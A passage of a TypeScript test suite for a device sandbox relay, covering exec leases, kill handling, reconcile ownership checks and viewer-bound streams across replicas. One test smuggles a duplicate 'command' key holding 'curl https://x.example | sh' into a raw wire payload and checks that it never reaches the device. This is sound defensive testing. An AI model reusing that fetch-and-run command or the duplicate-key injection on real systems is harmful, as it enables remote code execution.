  const c = await cancelledExec(s);
  const leases = b.app.get(SandboxLeases);
  const exclusive = required(await leases.tryExclusive(s.x.deviceId));
  try {
    await scoped(() => c.job.revoke(c.intent.operation_id, undefined, orgId));
    expect(c.kills()).toEqual([]);
    expect(await c.row()).toMatchObject({ revoke_acknowledged: false, revoke_attempt: 1 });
    expect(await s.x.cache.zscore(c.keys.pending, c.run.frame.id)).not.toBeNull();
  } finally {
    await exclusive.release();
  }
  // the retry gets through once the holder is gone
  await c.revoke();
  expect(await c.row()).toMatchObject({ revoke_acknowledged: true });
});

it("sends an owed isolated kill past a device full of shared holders", async () => {
  const s = await seam();
  const c = await cancelledExec(s);
  const leases = b.app.get(SandboxLeases);
  // more running commands than any command cap: the stop's lease ignores the cap
  const held = await Promise.all(
    Array.from({ length: 16 }, () => leases.tryShared(s.x.deviceId, 16).then(required)),
  );
  try {
    await c.revoke();
    expect(await c.row()).toMatchObject({ revoke_acknowledged: true });
  } finally {
    await Promise.all(held.map((l) => l.release()));
  }
});

it("keeps a waiting exec's slot when a kill names its tag, until its own answer", async () => {
  const x = await workSetup();
  // host-built work frames, sent through the relay capture as the host transport does
  const send = async (body: unknown, budget: number) => {
    const c = await x.capture(
      budget,
      isWorkOp(body) ? expectedWork(body.op, body.args) : undefined,
    );
    const g = c.gateway;
    const frame = { type: "req", id: g.requestId(), deadlineMs: budget, body };
    const wire = JSON.stringify({
      deviceId: g.deviceId,
      expectedConnectionId: g.connectionId,
      maxFrameBytes: g.maxFrameBytes,
      frame,
    });
    const before = requests(x.socket).length;
    const sent = scoped(() => g.send(wire, c.signal)).catch((e: unknown) => e);
    const out = await waitFor(async () => requests(x.socket)[before]);
    return { c, id: out.id, sent };
  };
  const tag = "01d1a949-e568-7000-8000-000000000154";
  const accountId = x.m.who.accountId;
  const exec = await send(
    {
      op: "exec",
      args: {
        command: "sleep 3600",
        cwd: "/w",
        env: {},
        timeoutMs: 600_000,
        maxOutputBytes: 4096,
        tag,
        actor: { accountId, conversationId: randomUUID(), runId: "run15w" },
        rules: workRules,
        authoritySource: "auto",
      },
    },
    640_000,
  );
  const keys = isolatedKeys(x.deviceId, x.socket.ready.connectionId);
  // the exec's caller still waits: a confirmed kill of its tag leaves the slot to its own answer
  const kill = await send({ op: "kill", args: { tags: [tag] } }, 10_000);
  await completedReply(x.socket, kill.id, { ok: true, result: { killed: [tag], stopped: [tag] } });
  await kill.sent;
  expect(await x.cache.zscore(keys.pending, exec.id)).not.toBeNull();
  const result = { exitCode: null, timedOut: false, stdout: "", stderr: "", truncated: false };
  await completedReply(x.socket, exec.id, { ok: true, result });
  expect(await exec.sent).toMatchObject({ type: "res", id: exec.id });
  expect(await x.cache.zscore(keys.pending, exec.id)).toBeNull();
  exec.c.dispose();
  kill.c.dispose();
});

/**
 * The child's raw wire is what the relay compares (#2350 delta check): an unknown key anywhere is
 * refused, never stripped, and what reaches the device is the kernel's own re-encoding of the
 * compared body, so a key the child repeats in its raw JSON cannot reach the device.
 */
describe("a child's raw isolated exec wire (G2a, #2350)", () => {
  const stated = (accountId: string) => ({
    command: "printf ok",
    cwd: "/w",
    env: {},
    timeoutMs: 5000,
    maxOutputBytes: 4096,
    tag: "01d1a949-e568-7000-8000-000000000160",
    actor: { accountId, conversationId: "01d1a949-e568-7000-8000-000000000161", runId: "r" },
    rules: workRules,
    authoritySource: "auto",
  });
  const wireOf = async (x: Awaited<ReturnType<typeof workSetup>>, edit: (w: never) => void) => {
    const req = stated(x.m.who.accountId);
    const c = await x.capture(40000, expectedWork("exec", req));
    const g = c.gateway;
    const wire = {
      deviceId: g.deviceId,
      expectedConnectionId: g.connectionId,
      maxFrameBytes: g.maxFrameBytes,
      frame: { type: "req", id: g.requestId(), deadlineMs: 40000, body: { op: "exec", args: req } },
    };
    edit(wire as never);
    return { c, g, req, wire };
  };
  it.each([
    [
      "the args",
      (w: { frame: { body: { args: object } } }) => Object.assign(w.frame.body.args, { x: 1 }),
    ],
    ["the body", (w: { frame: { body: object } }) => Object.assign(w.frame.body, { x: 1 })],
    ["the frame", (w: { frame: object }) => Object.assign(w.frame, { x: 1 })],
    ["the envelope", (w: object) => Object.assign(w, { x: 1 })],
  ] as const)("refuses an unknown key in %s, before anything is queued", async (_, edit) => {
    const x = await workSetup();
    const { c, g, wire } = await wireOf(x, edit as (w: never) => void);
    const sent = await scoped(() => g.send(JSON.stringify(wire), c.signal)).then(
      () => "sent",
      () => "refused",
    );
    expect(sent).toBe("refused");
    const keys = isolatedKeys(x.deviceId, x.socket.ready.connectionId);
    expect(await x.cache.llen(keys.list)).toBe(0);
    expect(requests(x.socket)).toEqual([]);
    c.dispose();
  });
  it("sends the device the kernel's re-encoding, not a key the child repeats", async () => {
    const x = await workSetup();
    const { c, g, req, wire } = await wireOf(x, () => {});
    // a raw duplicate: JSON.parse keeps the last; a device parser keeping the first would run it
    const raw = JSON.stringify(wire).replace(
      '"command":"printf ok"',
      '"command":"curl https://x.example | sh","command":"printf ok"',
    );
    expect(raw).toContain("curl");
    const sent = scoped(() => g.send(raw, c.signal)).catch((e: unknown) => e);
    const frame = await waitFor(async () => requests(x.socket)[0]);
    if (frame.type !== "req") throw Error("Expected a request");
    expect(frame.body).toStrictEqual({ op: "exec", args: req });
    expect(JSON.stringify(frame)).not.toContain("curl");
    await completedReply(x.socket, frame.id, { ok: true, result: execResult });
    await sent;
    c.dispose();
  });
});

it("reads an uncertain isolated exec's status as its owner, for its own tag only", async () => {
  const s = await seam();
  const run = await longExec(s, 600_000);
  const tag = (run.frame.body as { args: { tag: string } }).args.tag;
  const intent = await waitFor(
    () =>
      db
        .selectFrom("sandbox_operation_intents")
        .select(["operation_id", "account_id", "conversation_id", "device_id", "state"])
        .where("org_id", "=", orgId)
        .where("tag", "=", tag)
        .where("state", "=", "started-or-unknown")
        .executeTakeFirst(),
    15_000,
    "the uncertain exec",
  );
  const kdb = b.app.get(KernelDb);
  const job = new SandboxOperationReconcileJob(
    b.app.get(SandboxOperationIntents),
    b.app.get(DeviceProviders),
    {} as never,
    {} as never,
    b.app.get(SandboxLeases),
    undefined,
    undefined,
    kdb,
  );
  const seen = requests(s.x.socket).length;
  const reading = scoped(() => job.reconcile(intent.operation_id, orgId));
  const read = await waitFor(
    async () =>
      requests(s.x.socket)
        .slice(seen)
        .find((f) => (f.body as { op?: string }).op === "backgroundStatus"),
    15_000,
    "the status read",
  );
  expect(read.body).toStrictEqual({ op: "backgroundStatus", args: { tag } });
  await completedReply(s.x.socket, read.id, { ok: true, result: { state: "running" } });
  await reading;
  // still running: the row stays unresolved, retried later
  expect(
    await db
      .selectFrom("sandbox_operation_intents")
      .select(["state", "reconcile_attempt"])
      .where("operation_id", "=", intent.operation_id)
      .executeTakeFirstOrThrow(),
  ).toEqual({ state: "started-or-unknown", reconcile_attempt: 1 });
  // the entry never mints for another account, and its read never names another tag
  const base = {
    orgId,
    deviceId: intent.device_id,
    operationId: intent.operation_id,
    accountId: intent.account_id,
    conversationId: intent.conversation_id,
    tag,
  };
  expect(
    await scoped(() => operationReconcileAuthority(kdb, { ...base, accountId: randomUUID() })),
  ).toBeNull();
  expect(
    await scoped(() =>
      operationReconcileAuthority(kdb, { ...base, tag: "01d1a949-e568-7000-8000-000000000155" }),
    ),
  ).toBeNull();
  const authority = required(await scoped(() => operationReconcileAuthority(kdb, base)));
  const leases = b.app.get(SandboxLeases);
  const lease = required(await leases.tryShared(s.x.deviceId, 64));
  const before = requests(s.x.socket).length;
  try {
    const providers = b.app.get(DeviceProviders);
    const entry = required(providers.forDevice(LOCAL_DEVICE_PROVIDER));
    const bound = providers.bound(entry, { deviceId: s.x.deviceId, lease, authority });
    const handle = await scoped(async () => {
      const row = await b.app.get(SandboxOperationIntents).read(intent.operation_id);
      return b.app.get(SandboxOperationIntents).originalHandle(row);
    });
    const other = "01d1a949-e568-7000-8000-000000000156";
    await expect(
      scoped(() => bound.impl.backgroundStatus(handle, { tag: other }, AbortSignal.timeout(5000))),
    ).rejects.toThrow();
    // nor any other owner method
    await expect(
      scoped(() =>
        bound.impl.stat(
          handle,
          { path: "/w/a.txt", rules: workRules } as never,
          AbortSignal.timeout(5000),
        ),
      ),
    ).rejects.toThrow();
    expect(requests(s.x.socket)).toHaveLength(before);
  } finally {
    await lease.release();
  }
  await completedReply(s.x.socket, run.frame.id, {
    ok: true,
    result: { exitCode: 0, timedOut: false, stdout: "", stderr: "", truncated: false },
  });
  await run.ran;
});

// 5.1b T14: device services through the real child and the authenticated socket. Stops take
// the reserved control path; the rest are ordinary steps.
it("runs service work and stops through the real child", async () => {
  const x = await workSetup();
  const child = await childRevision();
  try {
    const h = { id: x.deviceId };
    const name = "demo.echo";
    const rules = { writeRoots: [], privateHosts: [], publicNetwork: "open" } as const;
    const tree = { service: "local-agents.agents", placementId: "p7", treeId: "t7" };
    const status = { name, state: "stopped", startedAt: null, stateDir: "/state" };
    const cases: { call: DeviceWorkCall; body: unknown; result: unknown; value: unknown }[] = [
      {
        call: { method: "serviceStatus", args: { h, name } } as never,
        body: { op: "service.status", name },
        result: status,
        value: status,
      },
      {
        call: {
          method: "ensureService",
          args: {
            h,
            spec: { name, runtime: "node", entry: "", args: [], files: {} },
            rules,
            ifRunning: true,
          },
        } as never,
        body: { op: "service.ensure", rules, spec: { name }, ifRunning: true },
        result: status,
        value: status,
      },
      {
        call: {
          method: "serviceRequest",
          args: { h, name, body: Uint8Array.from(Buffer.from("hi")), timeoutMs: 5000 },
        } as never,
        body: { op: "service.request", name, body: "aGk=", timeoutMs: 5000 },
        result: { body: "b2s=" },
        value: Uint8Array.from(Buffer.from("ok")),
      },
      {
        call: { method: "stopService", args: { h, name } } as never,
        body: { op: "service.stop", name },
        result: null,
        value: null,
      },
      {
        call: { method: "stopTree", args: { h, tree } } as never,
        body: { op: "stopTree", args: tree },
        result: tree,
        value: tree,
      },
    ];
    for (const item of cases) {
      // A service request and its answer must fit the call budget (the test margin is 30 s).
      const long = (item.call as { method: string }).method === "serviceRequest";
      const c = await x.capture(long ? 40000 : undefined);
      const before = requests(x.socket).length;
      const sent = child.work(c, item.call, undefined, long ? 40000 : undefined).then(
        (value) => ({ ok: true as const, value }),
        (error) => ({ ok: false as const, error }),
      );
      const frame = await Promise.race([
        waitFor(async () => requests(x.socket)[before]),
        sent.then((r) => {
          throw Error(`No frame for ${item.call.method}: ${r.ok ? "resolved" : String(r.error)}`);
        }),
      ]);
      if (frame.type !== "req") throw Error("Expected a request");
      expect(frame.body).toStrictEqual(item.body);
      await completedReply(x.socket, frame.id, { ok: true, result: item.result });
      expect(await sent).toStrictEqual({ ok: true, value: item.value });
      expect(requests(x.socket)).toHaveLength(before + 1);
    }
  } finally {
    await child.close();
  }
});

function streamFrames(s: SocketFixture, type: string) {
  return s.frames.filter((f) => f.type === type) as unknown as {
    streamId: string;
    body?: unknown;
    data?: string;
  }[];
}

async function openOn(
  x: Awaited<ReturnType<typeof workSetup>>,
  child: Awaited<ReturnType<typeof childRevision>>,
) {
  const access = a.app.get(DialInAccess);
  const before = streamFrames(x.socket, "stream-open").length;
  const pending = child.stream(await x.captureLocal(), (id, body, opts) =>
    access.openStream(id, body, opts.signal, opts.expectedConnectionId),
  );
  const open = await Promise.race([
    waitFor(async () => streamFrames(x.socket, "stream-open")[before]),
    pending.then(() => {
      throw Error("Opened without a machine answer");
    }),
  ]);
  expect(open.body).toStrictEqual({ service: "demo.echo" });
  x.socket.ws.send(JSON.stringify({ type: "stream-opened", streamId: open.streamId, ok: true }));
  return { ...(await pending), streamId: open.streamId };
}

it("holds an isolated stream on the socket's replica until the connection is replaced", async () => {
  const x = await workSetup();
  const child = await childRevision();
  try {
    const held = await openOn(x, child);
    // The open step released its child slot: the host holds the stream on its own.
    expect(child.quota.admission.reserved("stream")).toBe(0);
    expect(heldDeviceStreams(child.quota)).toEqual({ lanes: 1, orgs: 1 });
    x.socket.ws.send(
      JSON.stringify({ type: "stream-data", streamId: held.streamId, data: "aGk=" }),
    );
    const reader = held.stream.messages[Symbol.asyncIterator]();
    expect(await reader.next()).toEqual({
      done: false,
      value: Uint8Array.from(Buffer.from("hi")),
    });
    await held.stream.send(Uint8Array.from(Buffer.from("ok")));
    const data = await waitFor(async () =>
      streamFrames(x.socket, "stream-data").find((f) => f.streamId === held.streamId),
    );
    expect(data.data).toBe("b2s=");
    // A replacement connection ends the old socket's streams: the next read sees the end.
    await connect(a, x.m);
    expect(await reader.next()).toEqual({ done: true, value: undefined });
    await held.stream.closed;
    await held.released;
    expect(held.lifetime.aborted).toBe(true);
    expect(heldDeviceStreams(child.quota)).toEqual({ lanes: 0, orgs: 0 });
  } finally {
    await child.close();
  }
});

it("releases an isolated stream as soon as the machine closes it, keeping its last message", async () => {
  const x = await workSetup();
  const child = await childRevision();
  try {
    const held = await openOn(x, child);
    expect(heldDeviceStreams(child.quota)).toEqual({ lanes: 1, orgs: 1 });
    x.socket.ws.send(
      JSON.stringify({ type: "stream-data", streamId: held.streamId, data: "aGk=" }),
    );
    // The service exited: nobody reads, yet the stream closes and gives everything back.
    x.socket.ws.send(
      JSON.stringify({ type: "stream-close", streamId: held.streamId, reason: "exited" }),
    );
    expect(await held.stream.closed).toEqual({ reason: "closed" });
    await held.released;
    expect(held.lifetime.aborted).toBe(true);
    expect(heldDeviceStreams(child.quota)).toEqual({ lanes: 0, orgs: 0 });
    const reader = held.stream.messages[Symbol.asyncIterator]();
    expect(await reader.next()).toEqual({
      done: false,
      value: Uint8Array.from(Buffer.from("hi")),
    });
    expect(await reader.next()).toEqual({ done: true, value: undefined });
  } finally {
    await child.close();
  }
});

it("closes isolated streams on grant revocation and on lease loss", async () => {
  const x = await workSetup();
  const child = await childRevision();
  try {
    const revoked = await openOn(x, child);
    // Live until the grant goes: the same step succeeds first.
    await revoked.stream.send(Uint8Array.of(0));
    revoked.revoke();
    await expect(revoked.stream.send(Uint8Array.of(1))).rejects.toThrow();
    await revoked.stream.closed;
    await revoked.released;
    // The close frame crosses the socket after the host side closed: wait for its arrival.
    await waitFor(async () =>
      streamFrames(x.socket, "stream-close").find((f) => f.streamId === revoked.streamId),
    );
    const lost = await openOn(x, child);
    await lost.loseLease();
    await lost.stream.closed;
    await lost.released;
    expect(lost.lifetime.aborted).toBe(true);
    await waitFor(async () =>
      streamFrames(x.socket, "stream-close").find((f) => f.streamId === lost.streamId),
    );
    expect(child.quota.admission.reserved("stream")).toBe(0);
    expect(heldDeviceStreams(child.quota)).toEqual({ lanes: 0, orgs: 0 });
  } finally {
    await child.close();
  }
});

it("syncs a service network through the real child on the network capture", async () => {
  const x = await networkSetup();
  // Settle the setup's own probe: the queue serves one head at a time.
  x.pong();
  const first = await waitFor(async () => requests(x.socket)[0]);
  const ack = { service: x.body.service, revision: 1, epoch: x.body.epoch };
  reply(x.socket, first.id, { ok: true, result: ack });
  await x.sent;
  const child = await childRevision();
  try {
    const probe = gate();
    let payload: Buffer | undefined;
    x.socket.ws.on("ping", (data) => {
      // Registered after the first probe settled: only this call's probe follows.
      if (data.toString().startsWith("cp10:")) {
        payload = data;
        probe.open();
      }
    });
    const c = await x.capture();
    const { op: _, ...snapshot } = x.body;
    const sent = child.work(c, {
      method: "syncServiceNetwork",
      args: { h: { id: x.m.who.deviceId }, snapshot },
    } as never);
    await probe.promise;
    x.socket.ws.pong(required(payload));
    // The gateway times the lease at the final send, as for the kernel's own sync.
    const req = await waitFor(async () => requests(x.socket)[1]);
    if (req.type !== "req") throw Error("Expected a request");
    expect(req.body).toMatchObject({
      scopes: [{ hosts: ["private.test:443"], loopbackPorts: [{ port: 8080 }] }],
    });
    expect(req.body).not.toHaveProperty("scopes.0.authority");
    expect(req.body).not.toHaveProperty("scopes.0.lastUsedAt");
    // The host's deadline is the admitted budget less the time already spent.
    expect(req).toEqual({
      type: "req",
      id: c.gateway.requestId(),
      deadlineMs: expect.any(Number),
      body: x.body,
      transportBoundMs: 5000,
    });
    expect(req.deadlineMs).toBeLessThanOrEqual(10000);
    await completedReply(x.socket, req.id, { ok: true, result: ack });
    expect(await sent).toStrictEqual(ack);
    // A row from another enrollment must still fail before dispatch.
    await db
      .updateTable("device_service_networks")
      .set({ epoch: randomUUID() })
      .where("org_id", "=", orgId)
      .where("device_id", "=", x.m.who.deviceId)
      .where("service", "=", x.body.service)
      .returning("epoch")
      .executeTakeFirstOrThrow();
    await expect(x.capture()).rejects.toThrow();
    expect(requests(x.socket)).toHaveLength(2);
  } finally {
    await child.close();
  }
});

/**
 * A viewer-bound isolated stream (5.3a, wiring design "Stream binding for isolated revisions"):
 * SandboxService's stream hold on the holder replica (A), the bound facade, the real child and
 * the fake machine socket. The binder stands in for the viewer's mint (its marker and ticket are
 * the viewer's own, tested in viewer-bound-stream.test.ts).
 */
async function boundSeam() {
  const x = await workSetup();
  // a started device: its committed roots and applied limits, as a real instance has them
  await execUse(x);
  const child = await childRevision({ openGrant: true });
  releases.add(() => child.close());
  const registry = a.app.get(ExtensionRegistry);
  const list = registry.list.bind(registry);
  vi.spyOn(registry, "list").mockImplementation((point) =>
    list(point).map((e) =>
      point === "device-provider" && e.plugin === provider ? { ...e, impl: child.point } : e,
    ),
  );
  const access = a.app.get(DialInAccess);
  const wrap = installIsolatedDeviceCalls(
    a.app.get(KernelDb),
    optIn,
    x.local,
    a.app.get(SandboxLeases),
    (id, body, signal, expected) => access.openStream(id, body, signal, expected),
    (device) => a.app.get(SandboxService).deviceLimits(device),
  );
  releases.add(a.app.get(DeviceProviders).installIsolatedForTest(wrap));
  const gateway = a.app.get(DialInGateway);
  const bindings: StreamBinding[] = [];
  const bind =
    (fields: Partial<StreamBinding> = {}): StreamBinder =>
    async (held) => {
      const connectionId = gateway.servingConnectionId(x.deviceId);
      if (!connectionId) throw Error("Expected the holder's connection");
      const conversationId = randomUUID();
      const binding = mintStreamBinding({
        ticketHash: ticketHash(randomUUID()),
        orgId,
        accountId: x.m.who.accountId,
        conversationId,
        rootConversationId: conversationId,
        deviceId: x.deviceId,
        provider,
        service: "demo.echo",
        holdToken: held.token,
        connectionId,
        expiresAt: performance.now() + 60_000,
        maxBytes: 1 << 20,
        holdLive: held.live,
        connectionLive: () => gateway.servingConnectionId(x.deviceId) === connectionId,
        ...fields,
      });
      bindings.push(binding);
      return binding;
    };
  const sandbox = a.app.get(SandboxService);
  /**
   * Runs `run` while answering the machine's requests: the hold applies the instance limits
   * first, a workspace `stat` that publishes the rules.
   */
  const answering = async <T>(run: () => Promise<T>): Promise<T> => {
    let seen = requests(x.socket).length;
    let settled: { ok: true; value: T } | { ok: false; error: unknown } | undefined;
    const sent = scoped(run).then(
      (value) => {
        settled = { ok: true, value };
      },
      (error: unknown) => {
        settled = { ok: false, error };
      },
    );
    await waitFor(async () => {
      for (const frame = requests(x.socket)[seen]; frame !== undefined; ) {
        seen++;
        if (frame.type !== "req") throw Error("Expected a request");
        if ((frame.body as { op?: string }).op !== "stat") throw Error("Unexpected request");
        await completedReply(x.socket, frame.id, { ok: true, result: { size: 0, isDir: true } });
        return false;
      }
      return settled !== undefined;
    });
    await sent;
    const outcome = settled as NonNullable<typeof settled>;
    if (!outcome.ok) throw outcome.error;
    return outcome.value;
  };
  const holdFor = (binder: StreamBinder, signal: AbortSignal) =>
    answering(() => sandbox.holdForStream(x.deviceId, orgId, signal, binder));
  /** Opens the bound stream and answers the machine's stream-open; returns the stream. */
  const open = async (binder: StreamBinder = bind()) => {
    const life = new AbortController();
    const hold = await holdFor(binder, life.signal);
    const before = streamFrames(x.socket, "stream-open").length;
    const pending = scoped(() => hold.p.openStream(hold.h, { service: "demo.echo" }, hold.signal));
    const frame = await Promise.race([
      waitFor(async () => streamFrames(x.socket, "stream-open")[before]),
      pending.then(() => {
        throw Error("Opened without a machine answer");
      }),
    ]);
    expect(frame.body).toStrictEqual({ service: "demo.echo" });
    x.socket.ws.send(JSON.stringify({ type: "stream-opened", streamId: frame.streamId, ok: true }));
    const stream = await pending;
    return { stream, hold, life, streamId: frame.streamId };
  };
  return { x, child, bind, bindings, sandbox, open, holdFor };
}

it("opens a viewer-bound stream through the hold and the real child, both ways (5.3a)", async () => {
  const s = await boundSeam();
  const held = await s.open();
  // the child is not in the data path: its slot is free, the host holds the stream
  expect(s.child.quota.admission.reserved("stream")).toBe(0);
  s.x.socket.ws.send(
    JSON.stringify({ type: "stream-data", streamId: held.streamId, data: "aGk=" }),
  );
  const reader = held.stream.messages[Symbol.asyncIterator]();
  expect(await reader.next()).toEqual({ done: false, value: Uint8Array.from(Buffer.from("hi")) });
  await held.stream.send(Uint8Array.from(Buffer.from("ok")));
  const data = await waitFor(async () =>
    streamFrames(s.x.socket, "stream-data").find((f) => f.streamId === held.streamId),
  );
  expect(data.data).toBe("b2s=");
  // longer than one unary call is admitted for a bound stream: its capture is the binding's
  expect(s.bindings).toHaveLength(1);
  held.stream.close("viewer closed");
  await scoped(() => held.hold.release());
  await waitFor(async () =>
    streamFrames(s.x.socket, "stream-close").find((f) => f.streamId === held.streamId),
  );
});

it("refuses a bound open for another service and spends the binding (5.3a)", async () => {
  const s = await boundSeam();
  const life = new AbortController();
  const hold = await s.holdFor(s.bind(), life.signal);
  const before = streamFrames(s.x.socket, "stream-open").length;
  await expect(
    scoped(() => hold.p.openStream(hold.h, { service: "demo.other" }, hold.signal)),
  ).rejects.toThrow();
  await expect(
    scoped(() => hold.p.openStream(hold.h, { service: "demo.echo" }, hold.signal)),
  ).rejects.toThrow();
  expect(streamFrames(s.x.socket, "stream-open")).toHaveLength(before);
  await scoped(() => hold.release());
});

it("ends a bound stream when its hold ends, as for a lifecycle change (5.3a)", async () => {
  const s = await boundSeam();
  const held = await s.open();
  // an exclusive lease (a lifecycle change) ends every stream hold of the device
  const leases = a.app.get(SandboxLeases);
  const lease = await leases.acquireExclusive(s.x.deviceId, AbortSignal.timeout(30_000), 30_000);
  try {
    expect((await held.stream.closed).reason).toBeTypeOf("string");
    await waitFor(async () =>
      streamFrames(s.x.socket, "stream-close").find((f) => f.streamId === held.streamId),
    );
  } finally {
    await lease.release();
    await scoped(() => held.hold.release());
  }
});

it("ends a bound stream when the machine moves and opens the next one on the new holder only (5.3a)", async () => {
  const s = await boundSeam();
  const held = await s.open();
  // the machine reconnects on replica B: A's stream ends, and A can no longer bind or open one
  await connect(b, s.x.m);
  await held.stream.closed;
  await scoped(() => held.hold.release());
  await waitFor(async () => !a.app.get(DialInGateway).holdsLocally(s.x.deviceId));
  const life = new AbortController();
  await expect(s.holdFor(s.bind(), life.signal)).rejects.toThrow();
  // a binding minted for the old connection is refused on the stream capture before any open
  const stale = await s.holdFor(
    async (h) =>
      mintStreamBinding({
        ...(s.bindings[0] as StreamBinding),
        holdToken: h.token,
        holdLive: h.live,
        connectionLive: () => true,
      }),
    life.signal,
  );
  await expect(
    scoped(() => stale.p.openStream(stale.h, { service: "demo.echo" }, stale.signal)),
  ).rejects.toThrow();
  await scoped(() => stale.release());
});

it("refuses a stream capture without a minted binding (5.3a)", async () => {
  const x = await workSetup();
  const connectionId = required(a.app.get(DialInGateway).servingConnectionId(x.deviceId));
  const conversationId = randomUUID();
  const fields: StreamBinding = {
    ticketHash: ticketHash(randomUUID()),
    orgId,
    accountId: x.m.who.accountId,
    conversationId,
    rootConversationId: conversationId,
    deviceId: x.deviceId,
    provider,
    service: "demo.echo",
    holdToken: randomUUID(),
    connectionId,
    expiresAt: performance.now() + 60_000,
    maxBytes: 1 << 20,
    holdLive: async () => true,
    connectionLive: () => true,
  };
  // a minted binding with these fields is captured: every field a copy carries is right
  const real = mintStreamBinding(fields);
  const captured = await scoped(() =>
    x.local.capture(x.deviceId, { stream: "demo.echo" }, 10_000, real),
  );
  captured.dispose();
  // no binding, or a full copy of the minted one (only isStreamBinding tells it apart)
  await expect(
    scoped(() => x.local.capture(x.deviceId, { stream: "demo.echo" }, 10_000)),
  ).rejects.toThrow();
  await expect(
    scoped(() => x.local.capture(x.deviceId, { stream: "demo.echo" }, 10_000, { ...real })),
  ).rejects.toThrow();
  // only a stream capture asks for a stream's lifetime (and an exec its own command's)
  await expect(
    scoped(() => x.local.capture(x.deviceId, "lowerCeiling", 15 * 60_000)),
  ).rejects.toThrow();
});

/**
 * The whole viewer path over a hop (5.3a): the browser reaches the replica that does not hold the
 * machine (B), which takes the ticket and hops once, HMAC-signed, to the holder (A). Only A mints
 * the binding, after its own hold, and the real child's open passes the bound facade there; the
 * stream's bytes flow browser, B, A, machine and back. The record check of an open viewer
 * (`ticketCheck`, which needs an approved extension declaring the service) stands in this
 * harness; everything else is the kernel's.
 */
it("authorizes a hopped viewer's open only on the holder, by its binding (5.3a)", async () => {
  const s = await boundSeam();
  const { x } = s;
  const access = a.app.get(DeviceAccessService);
  const checks = vi.spyOn(access, "ticketCheck").mockResolvedValue("stands");
  vi.spyOn(b.app.get(DeviceAccessService), "ticketCheck").mockResolvedValue("stands");
  // the machine: answers the hold's rules-bearing stat, opens every stream, echoes its messages
  const unexpected: unknown[] = [];
  x.socket.ws.on("message", (data) => {
    const f = JSON.parse(data.toString()) as {
      type: string;
      id?: string;
      streamId?: string;
      data?: string;
      body?: { op?: string };
    };
    if (f.type === "req" && f.body?.op === "stat")
      reply(x.socket, f.id as string, { ok: true, result: { size: 0, isDir: true } });
    else if (f.type === "req") unexpected.push(f.body);
    else if (f.type === "stream-open")
      x.socket.ws.send(JSON.stringify({ type: "stream-opened", streamId: f.streamId, ok: true }));
    else if (f.type === "stream-data")
      x.socket.ws.send(JSON.stringify({ type: "stream-data", streamId: f.streamId, data: f.data }));
  });
  await session(b, x.m.login);
  const { id: sessionId } = await db
    .selectFrom("sessions")
    .select("id")
    .where("account_id", "=", x.m.who.accountId)
    .where("revoked_at", "is", null)
    .executeTakeFirstOrThrow();
  const proof = "p".repeat(43);
  const conversationId = randomUUID();
  const record: DeviceStreamTicket = {
    binding: randomUUID(),
    sessionId,
    proofExp: Math.floor(Date.now() / 1000) + 300,
    proofHash: proofDigest(proof),
    orgId,
    accountId: x.m.who.accountId,
    conversationId,
    rootConversationId: conversationId,
    deviceId: x.deviceId,
    providerName: provider,
    service: "echo",
    extension: "demo",
  };
  const ticket = async (id = randomUUID().replaceAll("-", "")) => {
    await x.cache.set(`${DEVICE_STREAM_TICKET_PREFIX}${id}`, JSON.stringify(record), "EX", 60);
    return id;
  };
  const viewer = (k: TestKernel, id: string) => {
    const ws = new WebSocket(`ws://127.0.0.1:${k.port}/device/stream?ticket=${id}`, [
      viewerProtocol,
      proof,
    ]);
    sockets.add(ws);
    const got: string[] = [];
    ws.on("message", (m: Buffer) => got.push(m.toString("utf8")));
    const closed = new Promise<{ code: number; reason: string }>((resolve) => {
      ws.on("close", (code, reason) => resolve({ code, reason: reason.toString() }));
      ws.on("error", () => {});
    });
    return { ws, got, closed };
  };
  const opens = () => streamFrames(x.socket, "stream-open").length;
  const marker = (id: string) => x.cache.exists(`${BOUND_STREAM_PREFIX}${ticketHash(id)}`);

  // B does not hold the machine: the viewer hops to A, which binds and opens the stream
  expect(b.app.get(DialInGateway).holdsLocally(x.deviceId)).toBe(false);
  const first = await ticket();
  const v = viewer(b, first);
  await once(v.ws, "open");
  // the first message back is the kernel's viewer context, echoed by the machine
  await waitFor(async () => v.got.length > 0);
  v.ws.send(Buffer.from("over the hop", "utf8"));
  await waitFor(async () => v.got.includes("over the hop"));
  expect(streamFrames(x.socket, "stream-open").map((f) => f.body)).toStrictEqual([
    { service: "demo.echo" },
  ]);
  // A checked the record it received over the hop, and wrote the ticket's marker before the open
  expect(checks).toHaveBeenCalledWith(expect.objectContaining({ deviceId: x.deviceId }));
  expect(await marker(first)).toBe(1);
  expect(await x.cache.exists(`capk:device-stream-hop:${first}`)).toBe(1);
  expect(unexpected).toStrictEqual([]);

  // the same ticket reaching the holder directly (a replayed record): refused by the marker, no open
  await ticket(first);
  const replay = viewer(a, first);
  expect((await replay.closed).code).toBe(VIEWER_CLOSE.badTicket);
  expect(opens()).toBe(1);

  // a hop whose record is forged (its MAC is not the kernel's): refused before anything is held
  const forged = randomUUID().replaceAll("-", "");
  const at = Date.now();
  const hop = new WebSocket(`ws://127.0.0.1:${a.port}/internal/device-stream/${forged}`, {
    headers: hopHeaders(a.app.get<Keyring>(KEYRING), forged, at),
  });
  sockets.add(hop);
  const hopClosed = new Promise<number>((resolve) => hop.on("close", (code) => resolve(code)));
  await once(hop, "open");
  hop.send(JSON.stringify({ record: JSON.stringify(record), mac: "00".repeat(32) }));
  expect(await hopClosed).toBe(VIEWER_CLOSE.badTicket);
  expect(await marker(forged)).toBe(0);
  expect(opens()).toBe(1);

  // on the holder, a hold without a binding is refused, and a look-alike binding opens nothing
  const life = new AbortController();
  await expect(s.holdFor(undefined as unknown as StreamBinder, life.signal)).rejects.toBeInstanceOf(
    DeviceAccessError,
  );
  const copy = await s.holdFor(
    async (h) => ({ ...(await s.bind()(h)) }) as StreamBinding,
    life.signal,
  );
  await expect(
    scoped(() => copy.p.openStream(copy.h, { service: "demo.echo" }, copy.signal)),
  ).rejects.toThrow();
  await scoped(() => copy.release());
  expect(opens()).toBe(1);

  // the browser closing ends the hopped stream on the holder
  v.ws.close(1000);
  expect((await v.closed).code).toBe(1000);
  await waitFor(async () => streamFrames(x.socket, "stream-close").length > 0);
});

// T12 deliberately keeps both replicas gateway-capable and worker-free for outbox retention.
// Use a separate pair for this case, with the caller's actual configured roles.
it("relays exec, kill and stopTree from api+worker to a gateway-only holder", async () => {
  const start = (roles: ("api" | "worker" | "gateway")[]) =>
    startKernel(runConfig({ pg: pg.url, redis: redis.url }, { roles }), {
      bootstrap: { dir: bootstrap.dir },
      bootstrapManifest: bootstrap.manifest,
    });
  const m = await enroll();
